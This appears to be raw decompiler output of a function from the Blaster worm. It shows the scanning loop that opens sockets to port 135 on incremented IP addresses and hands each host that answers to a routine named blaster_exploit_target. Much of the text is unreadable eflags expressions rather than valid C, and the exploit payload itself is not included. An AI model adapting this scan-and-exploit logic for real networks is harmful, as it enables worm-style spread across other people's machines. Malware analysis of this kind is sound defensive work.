extern char g_f531f0;
extern char g_f55380;
extern char g_f7dd0a;
extern char g_f7dd29;
extern char g_f7dd5d;
extern char g_f7dd8b;

void VM_1()
{
    int tmp_1631;  // tmp #1631
    int tmp_223;  // tmp #223
    int tmp_204;  // tmp #204
    int tmp_1664;  // tmp #1664
    int tmp_181;  // tmp #181
    int tmp_225;  // tmp #225
    unsigned int v0;  // [bp-0x1bc]
    unsigned int v1;  // [bp-0x1b4]
    char v2;  // [bp-0x194]
    char v3;  // [bp-0x18c]
    char v4;  // [bp-0x188]
    char v5;  // [bp-0x184]
    char v6;  // [bp-0x180]
    char v7;  // [bp-0x174]
    char v8;  // [bp-0x6c]
    char v9;  // [bp-0x5c]
    unsigned int v11;  // d
    unsigned int v12;  // id
    unsigned int v13;  // ac
    unsigned int v14;  // eax
    unsigned int v15;  // esi
    unsigned int v16;  // d
    unsigned int v17;  // id
    unsigned int v18;  // ac
    unsigned int v22;  // d
    unsigned int v23;  // id
    unsigned int v24;  // ac
    unsigned int v25;  // d
    unsigned int v26;  // id
    unsigned int v27;  // ac
    unsigned int v31;  // eax
    unsigned int v32;  // esi
    unsigned int v33;  // d
    unsigned int v34;  // id
    unsigned int v35;  // ac
    unsigned int v39;  // d
    unsigned int v40;  // id
    unsigned int v41;  // ac
    unsigned int v42;  // eax
    unsigned int v43;  // d
    unsigned int v44;  // id
    unsigned int v45;  // ac
    unsigned int v46;  // d
    unsigned int v47;  // id
    unsigned int v48;  // ac
    unsigned int v49;  // eax
    unsigned int v53;  // esi
    unsigned int v54;  // d
    unsigned int v55;  // id
    unsigned int v56;  // ac

    memset(&v8, NULL, 0x10);
    htons(135);
    g_f7dd8b = 0;
    g_f7dd5d = 2097734;
    do
    {
        v11 = (g_f7dd5d >> 10 == 1 ? -1 : 1);
        v12 = (g_f7dd5d >> 21 == 1 ? 1 : 0);
        v13 = (g_f7dd5d >> 18 == 1 ? 1 : 0);
        v14 = socket(2, 1, 0);
        g_f7dd0a = v14;
        *((int *)&(&v9)[4 * g_f7dd8b]) = g_f7dd0a;
        g_f7dd5d = [D] x86g_calculate_eflags_all(0x6<32>, Load(addr=0xf7dd0a<32>, size=4, endness=Iend_LE), 0xffffffff<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v11 & 0x400 | v12 * 0x200000 & 0x200000 | v13 * 0x40000 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v11 & 0x400 | v12 * 0x200000 & 0x200000 | v13 * 0x40000 & 0x40000) >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v11 & 0x400 | v12 * 0x200000 & 0x200000 | v13 * 0x40000 & 0x40000) >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
        if (((char)[D] x86g_calculate_eflags_all(0x6<32>, Load(addr=0xf7dd0a<32>, size=4, endness=Iend_LE), 0xffffffff<32>, 0x0<32>) & 64))
            goto LABEL_4e6f6e65313630363136363630;
        v15 = g_f7dd8b;
        v16 = (g_f7dd5d >> 10 == 1 ? -1 : 1);
        v17 = (g_f7dd5d >> 21 == 1 ? 1 : 0);
        v18 = (g_f7dd5d >> 18 == 1 ? 1 : 0);
        ioctlsocket(g_f7dd0a, 2147772030, &v4);
        tmp_223 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v16 & 0x400 | v17 * 0x200000 & 0x200000 | v18 * 0x40000 & 0x40000;
        tmp_1631 = (char)(([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v16 & 0x400 | v17 * 0x200000 & 0x200000 | v18 * 0x40000 & 0x40000) >> 10 & 1);
        g_f7dd8b = g_f7dd8b + 1;
        g_f7dd5d = [D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (tmp_1631 ? -1 : 1) & 0x400 | (tmp_223 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (tmp_223 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
    } while ((([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (tmp_1631 ? -1 : 1) & 0x400 | (tmp_223 >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (tmp_223 >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 128) >> 7 != (([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (tmp_1631 ? -1 : 1) & 0x400 | (tmp_223 >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (tmp_223 >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 0x800) >> 11);
    g_f7dd5d = 582 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v16 & 0x400 | v17 << 21 & 0x200000 | v18 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (tmp_223 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (tmp_223 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
    g_f7dd8b = 0;
    do
    {
        v22 = (g_f7dd5d >> 10 == 1 ? -1 : 1);
        v23 = (g_f7dd5d >> 21 == 1 ? 1 : 0);
        v24 = (g_f7dd5d >> 18 == 1 ? 1 : 0);
        blaster_increment_ip();
        tmp_204 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v22 & 0x400 | v23 * 0x200000 & 0x200000 | v24 * 0x40000 & 0x40000;
        v25 = (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v22 & 0x400 | v23 << 21 & 0x200000 | v24 << 18 & 0x40000) >> 10 == 1 ? -1 : 1);
        v26 = (tmp_204 >> 21 == 1 ? 1 : 0);
        v27 = (tmp_204 >> 18 == 1 ? 1 : 0);
        sprintf(&g_f55380, &g_f531f0);
        tmp_1664 = [D] x86g_calculate_eflags_all(0x3<32>, BaseOffset(stack_base, -444), 0x18<32>, 0x0<32>) | 514 | v25 & 0x400 | v26 * 0x200000 & 0x200000 | v27 * 0x40000 & 0x40000;
        v31 = inet_addr(&g_f55380);
        g_f7dd5d = [D] x86g_calculate_eflags_all(0x6<32>, eax<4>, 0xffffffff<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x3<32>, BaseOffset(stack_base, -444), 0x18<32>, 0x0<32>) | 514 | v25 & 0x400 | v26 << 21 & 0x200000 | v27 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (tmp_1664 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (tmp_1664 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
        if (((char)[D] x86g_calculate_eflags_all(0x6<32>, eax<4>, 0xffffffff<32>, 0x0<32>) & 64))
            goto LABEL_4e6f6e65313630363136363630;
        v32 = g_f7dd8b;
        v33 = (g_f7dd5d >> 10 == 1 ? -1 : 1);
        v34 = (g_f7dd5d >> 21 == 1 ? 1 : 0);
        v35 = (g_f7dd5d >> 18 == 1 ? 1 : 0);
        connect(*((int *)&(&v9)[4 * g_f7dd8b]), &v8, 16);
        g_f7dd8b = g_f7dd8b + 1;
        g_f7dd5d = [D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v33 & 0x400 | v34 * 0x200000 & 0x200000 | v35 * 0x40000 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v33 & 0x400 | v34 * 0x200000 & 0x200000 | v35 * 0x40000 & 0x40000) >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v33 & 0x400 | v34 * 0x200000 & 0x200000 | v35 * 0x40000 & 0x40000) >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
    } while ((([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v33 & 0x400 | v34 * 0x200000 & 0x200000 | v35 * 0x40000 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v33 & 0x400 | v34 * 0x200000 & 0x200000 | v35 * 0x40000 & 0x40000) >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v33 & 0x400 | v34 * 0x200000 & 0x200000 | v35 * 0x40000 & 0x40000) >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 128) >> 7 != (([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v33 & 0x400 | v34 * 0x200000 & 0x200000 | v35 * 0x40000 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v33 & 0x400 | v34 * 0x200000 & 0x200000 | v35 * 0x40000 & 0x40000) >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v33 & 0x400 | v34 * 0x200000 & 0x200000 | v35 * 0x40000 & 0x40000) >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 0x800) >> 11);
    Sleep(1800);
    g_f7dd5d = 582 | (g_f7dd5d >> 10 == 1 ? -1 : 1) & 0x400 | (g_f7dd5d >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (g_f7dd5d >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
    g_f7dd8b = 0;
    do
    {
        v39 = (g_f7dd5d >> 10 == 1 ? -1 : 1);
        v40 = (g_f7dd5d >> 21 == 1 ? 1 : 0);
        v41 = (g_f7dd5d >> 18 == 1 ? 1 : 0);
        v42 = select(0, NULL, &v7, NULL, &v2);
        v1 = v42;
        g_f7dd29 = *((int *)&(&v9)[4 * g_f7dd8b]);
        g_f7dd5d = [D] x86g_calculate_eflags_all(0x6<32>, Load(addr=stack_base-436, size=4, endness=Iend_LE), 0x1<32>, 0x0<32>) | 514 | v39 & 0x400 | v40 * 0x200000 & 0x200000 | v41 * 0x40000 & 0x40000;
        if (((char)[D] x86g_calculate_eflags_all(0x6<32>, Load(addr=stack_base-436, size=4, endness=Iend_LE), 0x1<32>, 0x0<32>) & 64))
        {
            v43 = (g_f7dd5d >> 10 == 1 ? -1 : 1);
            v44 = (g_f7dd5d >> 21 == 1 ? 1 : 0);
            v45 = (g_f7dd5d >> 18 == 1 ? 1 : 0);
            getpeername(g_f7dd29, &v5, &v3);
            tmp_181 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v43 & 0x400 | v44 * 0x200000 & 0x200000 | v45 * 0x40000 & 0x40000;
            v46 = (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v43 & 0x400 | v44 << 21 & 0x200000 | v45 << 18 & 0x40000) >> 10 == 1 ? -1 : 1);
            v47 = (tmp_181 >> 21 == 1 ? 1 : 0);
            v48 = (tmp_181 >> 18 == 1 ? 1 : 0);
            v49 = inet_ntoa(*((int *)&v6));
            tmp_225 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v46 & 0x400 | v47 * 0x200000 & 0x200000 | v48 * 0x40000 & 0x40000;
            v0 = v49;
            blaster_exploit_target(g_f7dd29, v0);
            g_f7dd5d = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v46 & 0x400 | v47 << 21 & 0x200000 | v48 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (tmp_225 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (tmp_225 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
        }
        v53 = g_f7dd8b;
        v54 = (g_f7dd5d >> 10 == 1 ? -1 : 1);
        v55 = (g_f7dd5d >> 21 == 1 ? 1 : 0);
        v56 = (g_f7dd5d >> 18 == 1 ? 1 : 0);
        closesocket(g_f7dd29);
        g_f7dd8b = g_f7dd8b + 1;
        g_f7dd5d = [D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v54 & 0x400 | v55 << 21 & 0x200000 | v56 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v54 & 0x400 | v55 << 21 & 0x200000 | v56 << 18 & 0x40000) >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v54 & 0x400 | v55 << 21 & 0x200000 | v56 << 18 & 0x40000) >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
    } while ((([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v54 & 0x400 | v55 << 21 & 0x200000 | v56 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v54 & 0x400 | v55 << 21 & 0x200000 | v56 << 18 & 0x40000) >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v54 & 0x400 | v55 << 21 & 0x200000 | v56 << 18 & 0x40000) >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 128) >> 7 != (([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v54 & 0x400 | v55 << 21 & 0x200000 | v56 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v54 & 0x400 | v55 << 21 & 0x200000 | v56 << 18 & 0x40000) >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v54 & 0x400 | v55 << 21 & 0x200000 | v56 << 18 & 0x40000) >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 0x800) >> 11);
LABEL_4e6f6e65313630363136363630:
    return;
}
